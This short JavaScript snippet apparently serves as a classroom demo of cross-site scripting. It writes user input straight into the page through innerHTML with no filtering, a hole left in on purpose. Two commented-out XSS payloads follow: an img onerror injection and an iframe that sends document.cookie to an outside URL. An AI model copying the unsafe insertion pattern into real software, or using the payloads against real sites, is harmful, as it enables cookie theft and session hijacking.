document.cookie = "userName=student"
document.cookie = "sessionId=7f3a9c2e51"
document.cookie = "theme=dark"

function testUserText (userText) {
  return userText
}
function insertUserText (userText) {
  var x = document.createElement('div')
  x.innerHTML = testUserText(userText)
  document.body.appendChild(x)
}

document.querySelector('input').onchange = function (event) {
  insertUserText(event.target.value)
}
// <img src="x" onerror="document.body.innerHTML = String.fromCharCode(88, 83, 83)">
// <IFRAME SRC=js/attack.html onmouseover="window.open('https://garevna.github.io/js-samples/js/attack.html#' + document.cookie, '_self')"></IFRAME>
